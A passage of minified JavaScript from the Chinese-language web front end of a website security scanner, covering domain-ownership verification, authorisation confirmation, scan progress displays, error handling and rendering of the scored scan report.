i=t.value,s=document.getElementById(e+"-btn"),r=s?s.textContent:"",a=function(){s&&(s.textContent="已复制",s.style.background="rgba(115,201,144,0.2)",s.style.color="#16a34a",s.style.borderColor="rgba(115,201,144,0.4)",setTimeout(function(){s.textContent=r,s.style.background="rgba(75,110,175,0.1)",s.style.color="#4f46e5",s.style.borderColor="rgba(75,110,175,0.3)"},1500))};if(navigator.clipboard&&window.isSecureContext)navigator.clipboard.writeText(i).then(a).catch(function(){t.select(),document.execCommand("copy"),a()});else{t.select();try{document.execCommand("copy"),a()}catch{z("复制失败，请手动选择")}}}function oo(e){try{if(!le()){z("请先登录后再使用"),Ae("profile");return}let t=document.getElementById("scan-url");t&&(t.value=e);let i=document.getElementById("auth-check-step1");i&&!i.checked&&(i.checked=!0,i.dispatchEvent(new Event("change")));try{let s=new Date().toISOString();localStorage.setItem("vs_auth_checked_at",s),fe("/api/scan-auth-log",{method:"POST",body:JSON.stringify({authorized_at:s})}).catch(function(){})}catch{}Ji()}catch(t){console.error("quickDemo error:",t),ve(t,"启动未完成："+(t.message||String(t)))}}function lo(){window._publicReportResult&&jt(window._publicReportResult)}function co(){let e=document.getElementById("scan-url"),t=e?e.value.trim():"";if(!t){z("请输入目标网址");return}/^https?:\/\//i.test(t)||(t="https://"+t,e&&(e.value=t));try{let g=new URL(t).hostname.toLowerCase();if(!g){z("网址格式不正确，请输入完整域名（如 example.com）");return}let c=/^(\d{1,3}\.){3}\d{1,3}$/.test(g)||g.indexOf(":")>=0,p=g==="localhost",v=g.indexOf(".")>=0;if(!c&&!p&&!v){z("网址格式不正确，请输入完整域名（如 example.com）或 IP 地址");return}}catch{z("网址格式不正确，请输入有效的 URL");return}Mt="vs-"+Math.random().toString(36).substring(2,10)+"-"+Date.now().toString(36);let i=pt(t),s=document.getElementById("verify-token"),r=document.getElementById("dns-record"),a=document.getElementById("verify-step-1"),o=document.getElementById("verify-step-2"),n=document.getElementById("verify-method-info"),l=document.getElementById("verify-confirm-btn");s&&(s.textContent=Mt),r&&(r.textContent="_vuln-sentinel."+i+' TXT "'+Mt+'"'),a&&(a.style.display="none"),o&&(o.style.display="block"),ri="",n&&(n.innerHTML="<p>请选择一种验证方式</p>"),l&&(l.disabled=!0)}function po(e,t){ri=t,document.querySelectorAll(".verify-method").forEach(function(r){r.classList.remove("selected")}),e&&e.classList.add("selected");let i=document.getElementById("verify-method-info");i&&(t==="dns"?i.innerHTML="<p>已选择 DNS TXT 验证。请在域名 DNS 管理中添加 TXT 记录后点击确认。</p>":i.innerHTML="<p>已选择网站文件验证。请在网站根目录创建验证文件后点击确认。</p>");let s=document.getElementById("verify-confirm-btn");s&&(s.disabled=!1)}function uo(){if(!le()){z("请先登录"),Ae("profile");return}let e=document.getElementById("scan-url"),t=e?e.value.trim():"";if(!t){z("请输入目标网址");return}if(/^https?:\/\//i.test(t)||(t="https://"+t,e&&(e.value=t)),!confirm(`跳过域名归属验证将直接进入扫描阶段。该选项仅适用于您已确认拥有该目标网站或正在测试环境使用的场景。

继续吗？`))return;let i=document.getElementById("scan-url-confirmed");i&&(i.value=t);let s=document.getElementById("auth-check");s&&(s.checked=!0),mt();let r=document.getElementById("verify-step-2"),a=document.getElementById("verify-step-3");r&&(r.style.display="none"),a&&(a.style.display="block"),z("已跳过验证，进入快速扫描")}function fo(){if(!ri){z("请先选择验证方式");return}if(!le()){z("请先登录"),Ae("profile");return}let e=document.getElementById("verify-confirm-btn"),t=document.getElementById("scan-url"),i=t?t.value.trim():"";if(!i){z("请输入目标网址");return}/^https?:\/\//i.test(i)||(i="https://"+i,t&&(t.value=i)),e&&(e.disabled=!0,e.textContent="正在查询 DNS / 下载验证文件..."),fe("/api/verify",{method:"POST",body:JSON.stringify({url:i,token:Mt,method:ri})}).then(function(s){return s.json()}).then(function(s){if(e&&(e.disabled=!1,e.textContent="我已添加验证信息，确认验证"),s.success){let r=document.getElementById("scan-url-confirmed");r&&(r.value=i);let a=document.getElementById("auth-check");a&&(a.checked=!0);try{mt()}catch{}let o=document.getElementById("verify-step-2"),n=document.getElementById("verify-step-3");o&&(o.style.display="none"),n&&(n.style.display="block"),z("验证通过："+(s.message||""))}else{z("验证失败："+(s.message||"未找到验证信息"),"error");let r=document.getElementById("verify-method-info");r&&(r.innerHTML='<p style="color:var(--danger)">'+k(s.message||"验证失败")+"</p>")}}).catch(function(s){e&&(e.disabled=!1,e.textContent="我已添加验证信息，确认验证"),ve(s,"验证请求失败："+s.message)})}function go(){Pt(Mt),z("令牌 已复制")}function vo(e,t,i){let s=100;return e.forEach(function(r){r.level==="高风险"?s-=18:r.level==="中风险"?s-=10:r.level==="低风险"&&(s-=4)}),t&&(s+=12),i&&(s+=10),Math.max(10,Math.min(98,s))}function Ki(){try{if(Se){z("扫描进行中，请稍候");return}if(!le()&&!vr(hr())){z("请先登录后再使用扫描功能"),Ae("profile");return}Se=!0,ue("scan-btn",!0),ue("scan-btn-step1",!0);let e=document.getElementById("auth-check"),t=document.getElementById("auth-check-step1"),i=e&&e.checked||t&&t.checked||!1;if(!i){Se=!1,ue("scan-btn",!1),ue("scan-btn-step1",!1),z("请确认你拥有该域名或已获得授权。未经授权的安全扫描可能违反法律法规。");return}e&&!e.checked&&(e.checked=!0);try{let c=new Date().toISOString();localStorage.setItem("vs_auth_checked_at",c),fe("/api/scan-auth-log",{method:"POST",body:JSON.stringify({authorized_at:c})}).catch(function(){})}catch{}let s=document.getElementById("scan-url-confirmed"),r=s?s.value.trim():"";if(!r){let c=document.getElementById("scan-url");r=c?c.value.trim():"",r&&s&&(s.value=r)}if(!r){Se=!1,ue("scan-btn",!1),z("请输入有效网址");return}/^https?:\/\//i.test(r)||(r="https://"+r);try{let p=new URL(r).hostname.toLowerCase();if(!p){Se=!1,ue("scan-btn",!1),z("网址格式不正确，请输入完整域名（如 example.com）");return}let v=/^(\d{1,3}\.){3}\d{1,3}$/.test(p)||p.indexOf(":")>=0,b=p==="localhost",h=p.indexOf(".")>=0;if(!v&&!b&&!h){Se=!1,ue("scan-btn",!1),z("网址格式不正确，请输入完整域名（如 example.com）或 IP 地址");return}}catch{Se=!1,ue("scan-btn",!1),z("网址格式不正确，请输入有效的 URL");return}let a=pt(r);Ae("result");let o='<div class="report-header fade-in-up"><div style="font-size:48px;margin-bottom:16px"></div><h2 style="margin-bottom:8px;font-size:clamp(16px,5vw,22px)">正在扫描 '+k(a)+`</h2><p style="color:var(--text-lighter);font-size:13px;margin-bottom:20px">安全扫描引擎正在执行目标扫描...</p><div style="max-width:min(320px,90vw);margin:0 auto 20px;background:rgba(255,255,255,0.1);border-radius:2px;height:8px;overflow:hidden"><div id="scan-progress-bar" style="height:100%;background:linear-gradient(90deg,#4b6eaf,#818cf8);width:5%;border-radius:2px;transition:width 0.3s"></div></div><div id="scan-progress-text" style="font-size:12px;color:var(--text-lighter)">正在初始化扫描引擎...</div><button onclick="cancelScan()" style="margin-top:20px;padding:10px 24px;background:rgba(199,84,80,0.15);color:#c75450;border:1px solid rgba(199,84,80,0.3);border-radius:2px;cursor:pointer;font-size:13px;font-weight:500;transition:background 0.15s" onmouseover="this.style.background='rgba(199,84,80,0.25)'" onmouseout="this.style.background='rgba(199,84,80,0.15)'"> 取消扫描</button></div>`,n=document.getElementById("result-content");n&&(n.innerHTML=o);let l=document.querySelector('input[name="scan-depth"]:checked'),g=(l&&l.value||"standard")==="deep";mr(r,a,g,i)}catch(e){console.error("startScan error:",e),Se=!1,ue("scan-btn",!1),ue("scan-btn-step1",!1);let t=document.getElementById("result-content");t?t.innerHTML='<div class="card" style="text-align:center;padding:40px 20px"><div style="font-size:48px;margin-bottom:12px">错误：</div><h3 style="color:var(--danger);margin-bottom:8px">启动失败</h3><p style="color:var(--text-secondary);font-size:13px;margin-bottom:16px">页面在启动扫描时遇到问题。</p><p style="color:var(--text-lighter);font-size:12px;margin-bottom:16px">错误信息：'+k(e.message||String(e))+`</p><button class="btn btn-primary" onclick="navigateTo('home')"> 返回首页</button></div>`:ve(e,"启动失败："+(e.message||String(e)))}}function ho(){Se&&(Ne=!0,Se=!1,ue("scan-btn",!1),typeof Xe=="function"&&Xe(),typeof Bi=="function"&&Bi(),z("扫描已取消"),setTimeout(function(){Ae("home"),Ne=!1},300))}function mr(e,t,i,s){br();let a=setTimeout(function(){Ne||(Xe(),setTimeout(function(){Ne||(Bt("扫描超时，目标网站可能响应缓慢或无法访问。请检查网址是否正确，或稍后重试。",e),Se=!1,ue("scan-btn",!1),ue("scan-btn-step1",!1),ue("scan-btn-step1",!1))},600))},i?12e4:6e4);Wi({url:e,depth:i?"deep":"standard",authorized:!!s}).then(function(o){if(!Ne){if(clearTimeout(a),di(o)){Xe(),setTimeout(function(){if(Ne)return;z(ii(o),"error");let n=document.getElementById("result-content");n&&(n.innerHTML='<div class="card" style="text-align:center;padding:36px 20px"><div style="font-size:44px;margin-bottom:12px">额度不足</div><h3 style="margin:0 0 8px;color:var(--warning)">当前额度不够继续扫描</h3><p style="color:var(--text-secondary);font-size:13px;line-height:1.7;margin:0 0 16px">'+k(ii(o))+`</p><button class="btn btn-primary" onclick="navigateTo('billing')">去充值</button> <button class="btn btn-secondary" onclick="navigateTo('profile')">查看额度</button></div>`),je(),Se=!1,ue("scan-btn",!1)},600);return}if(o._status&&o._status>=400){Xe(),setTimeout(function(){if(Ne)return;let n=We(o);o._status===403?n=n+`

如需扫描自有域名，请先完成域名归属验证；如果只是体验功能，请改用 example.com、httpbin.org 等公开演示站点。`:o._status===429&&(n="扫描请求过于频繁，请等待 1 分钟后重试。"),Bt(n,e),Se=!1,ue("scan-btn",!1)},600);return}if(o.error){Xe(),setTimeout(function(){Ne||(Bt(We(o),e),Se=!1,ue("scan-btn",!1))},600);return}Xe(),setTimeout(function(){if(Ne)return;let n=mo(e,o);ce=n,Sr(),jt(n),Se=!1,ue("scan-btn",!1),ue("scan-btn-step1",!1),je()},400)}}).catch(function(o){Ne||(clearTimeout(a),Xe(),setTimeout(function(){if(Ne)return;let n=ye(o)?"登录已过期，请重新登录后再扫描":yt(o)||"扫描服务连接失败，请检查网络或稍后重试";Bt(n,e),Se=!1,ue("scan-btn",!1),ue("scan-btn-step1",!1)},600))})}function mo(e,t){let i=pt(e);t=t||{};let s=Array.isArray(t.findings)?t.findings:[];s.forEach(function(n){if(n.severity&&!n.level_zh){let l={high:"高风险",medium:"中风险",low:"低风险",critical:"严重"};n.level_zh=l[n.severity]||"低风险",n.level=n.level_zh}});let r=t.score,a=t.risk_level,o={summary:"对 "+i+" 的真实安全扫描已完成。共发现 "+s.length+" 个安全问题，综合安全评分为 "+r+" 分（满分 100）。",priority:s.length>0?'优先修复标记为"高风险"的安全问题。':"安全状况良好，建议持续监控。",boundary:"本次检测基于真实 HTTP 响应头判断。"};return{url:e,time:new Date().toLocaleString("zh-CN"),score:r,risk_level:a,scan_mode:"real",scan_id:t.scan_id||null,ai_report:o,owasp_coverage:t.owasp_coverage||[],findings:s,header_details:t.header_details||[],info_leaks:t.info_leaks||[],cors:t.cors||null,cookie_issues:t.cookie_issues||[],raw_headers:t.raw_headers||{},is_https:t.is_https!==!1,restricted:t.restricted||!1,restricted_reason:t.restricted_reason||"",restricted_code:t.restricted_code||"",redirected:t.redirected||!1,redirect_reason:t.redirect_reason||"",headers:t.headers||t.raw_headers||{},waf:t.waf||(t.waf_list&&t.waf_list[0]?t.waf_list[0].name:null),ssl:t.ssl||t.ssl_info||{},duration_ms:t.duration_ms||0,report_share_id:t.report_share_id||null,discovered_at:s.length>0&&s[0].discovered_at?s[0].discovered_at:new Date().toISOString()}}function Bt(e,t){let i=document.getElementById("result-content");if(!i){setTimeout(function(){Bt(e,t)},0);return}let s=k(t),r=/login|redirect|spm|havana|sso|auth|signin/i.test(t),a=t.length>80,o="";try{let v=new URL(t);o=v.protocol+"//"+v.hostname}catch{}let n=e&&(e.indexOf("无法解析")!==-1||e.indexOf("DNS")!==-1);if(e&&e.indexOf("超时"),e&&e.indexOf("无法连接"),e&&(e.indexOf("域名归属验证")!==-1||e.indexOf("域名验证")!==-1)){let v='<div class="card" style="padding:24px;background:rgba(59,130,246,0.08);border:1px solid rgba(59,130,246,0.3);border-radius:2px;text-align:center;max-width:600px;margin:0 auto;">';v+='<div style="font-size:14px;font-weight:600;color:#4b6eaf;margin-bottom:12px">安全登录</div>',v+='<h3 style="margin:0 0 8px;color:#4b6eaf">深度扫描需要域名归属验证</h3>',v+='<p style="color:var(--text-secondary);margin:0 0 20px;font-size:14px;line-height:1.6">'+k(e)+"</p>",v+='<p style="color:var(--text-secondary);margin:0 0 20px;font-size:13px">为了符合安全要求，深度扫描（爬虫 + 漏洞探测）需要先证明您拥有该域名。</p>',v+='<div style="display:flex;gap:12px;justify-content:center;flex-wrap:wrap">',v+=`<button onclick="document.getElementById('scan-url').value='`+s+`'; goVerifyStep2();" class="btn-primary" style="padding:10px 20px;border-radius:2px;border:none;background:#4b6eaf;color:white;cursor:pointer;font-size:14px">立即验证域名</button>`,v+=`<button onclick="startScanDirect('`+s+`', false)" class="btn-secondary" style="padding:10px 20px;border-radius:2px;border:1px solid var(--border);background:transparent;color:var(--text-primary);cursor:pointer;font-size:14px">改用普通扫描</button>`,v+="</div></div>",i.innerHTML=v;return}let u="扫描未完成",g=e,c=["&#x2022; 目标站点可能拒绝自动化请求（反爬机制）","&#x2022; 目标需要登录或身份认证","&#x2022; 当前 URL 是跳转/登录链接，不是主站","&#x2022; 网站设置了访问限制（如 IP 黑名单）","&#x2022; 网站已下线或服务器故障"];n&&(u="域名无法解析",c=["&#x2022; 网址拼写错误，或域名尚未注册","&#x2022; DNS 服务器暂时无法解析","&#x2022; 本地网络 DNS 配置问题"]);let p='<div class="report-header fade-in-up">';p+='<div style="margin-bottom:12px">',p+='<span style="display:inline-flex;align-items:center;gap:4px;background:rgba(199,84,80,0.15);color:#c75450;border:1px solid rgba(199,84,80,0.3);border-radius:2px;padding:4px 12px;font-size:12px;font-weight:700">扫描未完成</span>',p+="</div>",p+='<div class="score-ring-wrap">',p+='<div class="score-ring" style="background:#3c3f41">',p+='<div class="score-value" style="color:#fff">--</div>',p+='<div class="score-label" style="color:rgba(255,255,255,0.7)">无法评分</div>',p+="</div></div>",p+='<div class="report-url">'+s+"</div>",p+='<div class="report-time">'+new Date().toLocaleString("zh-CN")+"</div>",p+='<span class="risk-badge high">未完成</span>',p+="</div>",p+='<div class="card fade-in-up" style="animation-delay:0.1s;text-align:center;padding:40px 20px">',p+='<div style="font-size:48px;margin-bottom:16px"></div>',p+='<h3 style="margin-bottom:12px;color:var(--danger)">'+u+"</h3>",p+='<p style="color:var(--text-light);margin-bottom:20px;max-width:400px;margin-left:auto;margin-right:auto">'+k(g)+"</p>",(r||a)&&(p+='<div style="background:rgba(240,167,50,0.1);border:1px solid rgba(240,167,50,0.3);border-radius:var(--radius-sm);padding:16px;text-align:left;font-size:13px;color:var(--text-secondary);line-height:2;margin-bottom:16px">',p+="<p><strong>提示： 检测到登录/跳转长链接</strong></p>",p+="<p>建议扫描网站主域名，而不是登录页或跳转链接。</p>",o&&(p+='<div style="margin-top:10px;text-align:center">',p+=`<button class="btn btn-primary" onclick="retryScanWithUrl('`+k(o)+`')" style="font-size:13px"> 改扫主域名：`+k(o)+"</button>",p+="</div>"),p+="</div>"),p+='<div style="background:var(--bg);border-radius:var(--radius-sm);padding:16px;text-align:left;font-size:13px;color:var(--text-secondary);line-height:2">',p+="<p><strong>可能的原因：</strong></p>",c.forEach(function(v){p+="<p>"+v+"</p>"}),p+="</div>",p+='<div style="margin-top:20px;text-align:left;border-top:1px solid var(--border);padding-top:20px">',p+='<label style="font-size:13px;font-weight:600;display:block;margin-bottom:6px">修改网址重新扫描：</label>',p+='<div style="display:flex;gap:8px">',p+='<input id="retry-url-input" type="url" value="'+s+'" style="flex:1;padding:10px 14px;border:2px solid var(--border);border-radius:2px;font-size:14px;outline:none" />',p+='<button class="btn btn-primary" onclick="retryScan()" style="white-space:nowrap"> 重试</button>',p+="</div>",p+='<div style="margin-top:12px;text-align:center">',p+='<button onclick="backToScanInput()" style="background:none;border:none;color:var(--primary);font-size:13px;cursor:pointer"><- 返回修改网址</button>',p+="</div></div>",p+="</div>",i.innerHTML=p,Ae("result")}function bo(e){Se=!1,ue("scan-btn",!1);let t=document.getElementById("scan-url");t&&(t.value=e),Ki()}function yo(){Se=!1,ue("scan-btn",!1);let e=document.getElementById("verify-step-1"),t=document.getElementById("verify-step-2"),i=document.getElementById("verify-step-3");e&&(e.style.display="block"),t&&(t.style.display="none"),i&&(i.style.display="none");let s=document.getElementById("result-content");s&&(s.innerHTML=""),Ae("scan")}function xo(){Se=!1,ue("scan-btn",!1);let e=document.getElementById("retry-url-input");if(!e)return;let t=e.value.trim();if(!t){z("请输入有效网址");return}let i=document.getElementById("auth-check");if(!i||!i.checked){z("请确认你拥有该域名或已获得授权。未经授权的安全扫描可能违反法律法规。");return}/^https?:\/\//i.test(t)||(t="https://"+t),e.value=t;let s=pt(t),r=document.getElementById("result-content");if(!r)return;let o=[{id:"dns",label:"DNS 解析",detail:s},{id:"connect",label:"TCP 连接",detail:"443/80 端口"},{id:"headers",label:"响应头判断",detail:"9 项安全头"},{id:"ssl",label:"SSL 证书检查",detail:"证书链/有效期"},{id:"sensitive",label:"敏感路径扫描",detail:"12 个路径"},{id:"waf",label:"WAF 识别",detail:"6 类厂商指纹"},{id:"report",label:"报告",detail:"评分/建议"}].map(function(g,c){return'<div id="stage-'+g.id+'" class="scan-stage" style="display:flex;align-items:center;gap:10px;padding:10px 12px;background:rgba(255,255,255,0.04);border:1px solid rgba(255,255,255,0.06);border-radius:2px;margin-bottom:6px;opacity:0.4;transition:all 0.3s"><div class="stage-icon" style="width:24px;height:24px;border-radius:50%;background:rgba(75,110,175,0.15);display:flex;align-items:center;justify-content:center;font-size:12px;color:#a5b4fc">...</div><div style="flex:1"><div style="font-size:13px;font-weight:600">'+g.label+'</div><div style="font-size:11px;color:var(--text-secondary)">'+g.detail+'</div></div><div class="stage-status" style="font-size:11px;color:var(--text-secondary)">等待</div></div>'}).join(""),n='<div class="report-header fade-in-up"><div style="position:relative;height:160px;margin-bottom:16px;display:flex;align-items:center;justify-content:center"><div id="scan-3d-orbit" style="position:relative;width:140px;height:140px"><div style="position:absolute;inset:0;border-radius:50%;border:2px solid rgba(75,110,175,0.3);animation:spin 3s linear infinite"></div><div style="position:absolute;inset:14px;border-radius:50%;border:2px solid rgba(168,85,247,0.4);animation:spin 2s linear infinite reverse"></div><div style="position:absolute;inset:28px;border-radius:50%;border:2px solid rgba(115,201,144,0.3);animation:spin 4s linear infinite"></div><div style="position:absolute;inset:0;border-radius:50%;border:2px solid rgba(75,110,175,0.4);animation:pulse-ring 2s ease-out infinite"></div><div style="position:absolute;inset:0;border-radius:50%;border:2px solid rgba(168,85,247,0.3);animation:pulse-ring 2s ease-out infinite 0.6s"></div><div id="scan-3d-core" style="position:absolute;inset:42px;border-radius:50%;background:radial-gradient(circle,rgba(75,110,175,0.7),rgba(75,110,175,0.15));display:flex;flex-direction:column;align-items:center;justify-content:center;color:#fff;box-shadow:0 0 30px rgba(75,110,175,0.5)"><span id="scan-percent" style="font-size:26px;font-weight:800;line-height:1">0%</span><span style="font-size:9px;opacity:0.8;margin-top:2px">扫描中</span></div></div></div><div style="max-width:min(420px,calc(100% - 32px));margin:0 auto 16px"><div style="height:6px;background:rgba(255,255,255,0.1);border-radius:3px;overflow:hidden"><div id="scan-main-progress" style="height:100%;width:0%;background:#3c3f41;border-radius:3px;transition:width 0.5s ease;box-shadow:0 0 10px rgba(75,110,175,0.5)"></div></div></div><div id="scan-live-text" style="height:20px;font-size:12px;color:#a5b4fc;margin-bottom:14px;text-align:center;overflow:hidden;transition:all 0.3s"><span style="display:inline-block;animation:scan-text-glow 1.5s ease-in-out infinite">正在初始化扫描引擎...</span></div><h2 style="margin-bottom:6px;font-size:clamp(16px,5vw,20px)">正在扫描 '+k(s)+'</h2><p style="color:var(--text-lighter);font-size:12px;margin-bottom:18px">安全扫描引擎 · 7 阶段实时扫描中</p><div style="max-width:min(420px,calc(100% - 32px));margin:0 auto;text-align:left">'+o+`</div><button onclick="cancelScan()" style="margin-top:20px;padding:10px 24px;background:rgba(199,84,80,0.15);color:#c75450;border:1px solid rgba(199,84,80,0.3);border-radius:2px;cursor:pointer;font-size:13px;font-weight:600;transition:all 0.2s" onmouseover="this.style.background='rgba(199,84,80,0.25)'" onmouseout="this.style.background='rgba(199,84,80,0.15)'"> 取消扫描</button></div><style>@keyframes spin{from{transform:rotate(0)}to{transform:rotate(360deg)}}@keyframes pulse-ring{0%,100%{transform:scale(1);opacity:1}}@keyframes scan-text-glow{0%,100%{opacity:1}}</style>`;r.innerHTML=n,yr();let u=((document.querySelector('input[name="scan-depth"]:checked')||{}).value||"standard")==="deep";mr(t,s,u)}function ai(e,t){let i=document.getElementById("stage-"+e);if(!i)return;i.style.opacity="1";let s=i.querySelector(".stage-icon"),r=i.querySelector(".stage-status");t==="running"?(i.style.background="rgba(75,110,175,0.12)",i.style.borderColor="rgba(75,110,175,0.4)",s.style.background="rgba(75,110,175,0.4)",s.style.color="#fff",s.innerHTML="刷新",s.style.animation="spin 1s linear infinite",r.innerHTML='<span style="color:#a5b4fc">扫描中</span>'):t==="done"?(i.style.background="rgba(115,201,144,0.1)",i.style.borderColor="rgba(115,201,144,0.3)",s.style.background="rgba(115,201,144,0.3)",s.style.color="#73c990",s.style.animation="none",s.innerHTML="",r.innerHTML='<span style="color:#73c990">完成</span>'):t==="fail"&&(i.style.background="rgba(199,84,80,0.1)",i.style.borderColor="rgba(199,84,80,0.3)",s.style.background="rgba(199,84,80,0.3)",s.style.color="#c75450",s.style.animation="none",s.innerHTML="",r.innerHTML='<span style="color:#c75450">失败</span>')}function br(){let e=["dns","connect","headers","ssl","sensitive","waf","report"],t=0;Ge&&(clearInterval(Ge),Ge=null);function i(){t>0&&t<=e.length&&ai(e[t-1],"done"),t<e.length?(ai(e[t],"running"),t++):(clearInterval(Ge),Ge=null)}i(),Ge=setInterval(i,700)}function Xe(){Ge&&(clearInterval(Ge),Ge=null),["dns","connect","headers","ssl","sensitive","waf","report"].forEach(function(t){ai(t,"done")}),xr(100,"扫描完成，报告...")}function yr(){Re=0,Vt=0,De&&(clearInterval(De),De=null),Fe&&(Fe.forEach(function(t){clearTimeout(t)}),Fe=[]);let e=0;De=setInterval(function(){Re<30?e+=Math.random()*5+2:Re<60?e+=Math.random()*3+1:Re<85?e+=Math.random()*2+.5:e+=Math.random()*.8+.2,e=Math.min(e,95),Re<e&&(Re+=(e-Re)*.3,Re=Math.min(Re,95));let t=document.getElementById("scan-main-progress"),i=document.getElementById("scan-percent");if(t&&(t.style.width=Math.round(Re)+"%"),i&&(i.textContent=Math.round(Re)+"%"),Math.random()<.15&&Vt<yn.length-1){Vt++;let s=document.getElementById("scan-live-text");if(s){s.style.opacity="0";let r=setTimeout(function(){if(!De)return;let a=s.querySelector("span");a&&(a.textContent=yn[Vt]),s.style.opacity="1"},200);Fe||(Fe=[]),Fe.push(r)}}},200)}function Bi(){De&&(clearInterval(De),De=null),Fe&&(Fe.forEach(function(e){clearTimeout(e)}),Fe=[])}function xr(e,t){Re=e;let i=document.getElementById("scan-main-progress"),s=document.getElementById("scan-percent");if(i&&(i.style.width=e+"%"),s&&(s.textContent=Math.round(e)+"%"),t){let r=document.getElementById("scan-live-text");if(r){let a=r.querySelector("span");a&&(a.textContent=t)}}e>=100&&(De&&(clearInterval(De),De=null),Fe&&(Fe.forEach(function(r){clearTimeout(r)}),Fe=[]))}function wr(e){let t=[{name:"安全响应头",score:0},{name:"SSL/TLS",score:0},{name:"敏感文件",score:0},{name:"WAF 防护",score:0},{name:"漏洞检测",score:0}],i=e.findings||[];i.forEach(function(c){let p=(c.name||"").toLowerCase(),v=(c.owasp||"").toLowerCase();(p.indexOf("安全响应头")>=0||p.indexOf("响应头")>=0||v.indexOf("a05")>=0)&&(t[0].score=Math.max(t[0].score,c.level==="高风险"?30:c.level==="中风险"?60:80)),(p.indexOf("https")>=0||p.indexOf("ssl")>=0||p.indexOf("tls")>=0||p.indexOf("证书")>=0)&&(t[1].score=Math.max(t[1].score,c.level==="高风险"?30:c.level==="中风险"?60:80)),(p.indexOf("敏感文件")>=0||p.indexOf(".env")>=0||p.indexOf(".git")>=0||p.indexOf("暴露")>=0)&&(t[2].score=Math.max(t[2].score,c.level==="高风险"?30:c.level==="中风险"?60:80)),(p.indexOf("waf")>=0||p.indexOf("防火墙")>=0)&&(t[3].score=Math.max(t[3].score,c.level==="高风险"?30:c.level==="中风险"?60:80)),(p.indexOf("注入")>=0||p.indexOf("xss")>=0||p.indexOf("sql")>=0||p.indexOf("csrf")>=0)&&(t[4].score=Math.max(t[4].score,c.level==="高风险"?30:c.level==="中风险"?60:80))});let s=i.length>0;t.forEach(function(c){c.score===0&&(c.score=s?85:95)});let r=150,a=150,o=110,n=t.length,l=[],u='<svg viewBox="0 0 300 300" style="max-width:300px;margin:0 auto;display:block" aria-label="安全维度">';for(let c=1;c<=5;c++){let p=o*c/5,v=[];for(let b=0;b<n;b++){let h=-Math.PI/2+b*2*Math.PI/n;v.push((r+p*Math.cos(h)).toFixed(1)+","+(a+p*Math.sin(h)).toFixed(1))}u+='<polygon points="'+v.join(" ")+'" fill="none" stroke="rgba(75,110,175,0.15)" stroke-width="1"/>'}for(let c=0;c<n;c++){let p=-Math.PI/2+c*2*Math.PI/n;u+='<line x1="'+r+'" y1="'+a+'" x2="'+(r+o*Math.cos(p)).toFixed(1)+'" y2="'+(a+o*Math.sin(p)).toFixed(1)+'" stroke="rgba(75,110,175,0.2)" stroke-width="1"/>'}let g=[];for(let c=0;c<n;c++){let p=-Math.PI/2+c*2*Math.PI/n,v=o*t[c].score/100;g.push((r+v*Math.cos(p)).toFixed(1)+","+(a+v*Math.sin(p)).toFixed(1)),l.push({x:r+v*Math.cos(p),y:a+v*Math.sin(p),name:t[c].name,score:t[c].score})}return u+='<polygon points="'+g.join(" ")+'" fill="rgba(75,110,175,0.35)" stroke="#4b6eaf" stroke-width="2"/>',l.forEach(function(c){u+='<circle cx="'+c.x.toFixed(1)+'" cy="'+c.y.toFixed(1)+'" r="4" fill="#4b6eaf" stroke="#bbbbbb" stroke-width="1.5"/>'}),l.forEach(function(c,p){let v=-Math.PI/2+p*2*Math.PI/n,b=r+(o+22)*Math.cos(v),h=a+(o+22)*Math.sin(v),m=b<r-5?"end":b>r+5?"start":"middle";u+='<text x="'+b.toFixed(1)+'" y="'+h.toFixed(1)+'" text-anchor="'+m+'" dominant-baseline="middle" font-size="11" font-weight="600" fill="currentColor">'+k(c.name)+" "+c.score+"</text>"}),u+="</svg>",u}function jt(e){try{if(Ks(e)){fa(),Ae("result"),er(e),ce=e,Sr(e);return}e=e||{},e.findings=Array.isArray(e.findings)?e.findings:[],e.owasp_coverage=Array.isArray(e.owasp_coverage)?e.owasp_coverage:[],e.header_details=Array.isArray(e.header_details)?e.header_details:[],e.info_leaks=Array.isArray(e.info_leaks)?e.info_leaks:[],e.cookie_issues=Array.isArray(e.cookie_issues)?e.cookie_issues:[],e.waf=Array.isArray(e.waf)?e.waf:[],e.sensitive_paths=Array.isArray(e.sensitive_paths)?e.sensitive_paths:[],e.crawled_pages=Array.isArray(e.crawled_pages)?e.crawled_pages:[],e.vuln_tests=Array.isArray(e.vuln_tests)?e.vuln_tests:[],e.score_breakdown=Array.isArray(e.score_breakdown)?e.score_breakdown:[],e.owasp_coverage=Array.isArray(e.owasp_coverage)?e.owasp_coverage:[],e.ai_report=e.ai_report&&typeof e.ai_report=="object"?e.ai_report:{summary:"扫描完成",priority:"暂无优先事项"},e.score=typeof e.score=="number"?e.score:parseInt(e.score,10)||0,e.score=Math.max(0,Math.min(100,e.score)),e.raw_headers=e.raw_headers&&typeof e.raw_headers=="object"?e.raw_headers:{};let t=0,i=0,s=0;e.findings.forEach(function(d){d.level==="高风险"?t++:d.level==="中风险"?i++:s++});let r=e.score<50?"high":e.score<75?"medium":"low",a=Yt(e.score),o=bt(e.score),n="";n+='<div class="report-header fade-in-up">',n+='<div style="margin-bottom:12px">',e.restricted?n+='<span style="display:inline-flex;align-items:center;gap:4px;background:rgba(240,167,50,0.15);color:#f0a732;border:1px solid rgba(240,167,50,0.3);border-radius:2px;padding:4px 12px;font-size:12px;font-weight:700">受限扫描报告</span>':n+='<span style="display:inline-flex;align-items:center;gap:4px;background:rgba(115,201,144,0.15);color:#73c990;border:1px solid rgba(115,201,144,0.3);border-radius:2px;padding:4px 12px;font-size:12px;font-weight:700">真实扫描</span>',n+="</div>",e.tls_verify_skipped&&(n+='<div style="background:rgba(199,84,80,0.08);border:1px solid rgba(199,84,80,0.2);border-radius:2px;padding:12px 16px;margin-bottom:16px;text-align:left;font-size:13px;color:#c75450;line-height:1.6">',n+="<strong>诊断模式</strong><br/>",n+="当前扫描跳过了 TLS 证书验证，结果仅供诊断参考。生产环境建议开启 TLS_VERIFY=true。",n+="</div>"),e.restricted?(n+='<div style="background:rgba(240,167,50,0.08);border:1px solid rgba(240,167,50,0.2);border-radius:2px;padding:12px 16px;margin-bottom:16px;text-align:left;font-size:13px;color:#f0a732;line-height:1.6">',n+="<strong>受限扫描报告</strong><br/>",n+="目标可访问，但存在登录/WAF/反爬限制（HTTP "+(e.restricted_code||"")+"），<br/>",n+="本次扫描受到登录态、WAF 或反爬限制影响，部分结果仅供复核参考。",n+="</div>"):e.restricted_reason&&(n+='<div style="background:rgba(240,167,50,0.08);border:1px solid rgba(240,167,50,0.2);border-radius:2px;padding:12px 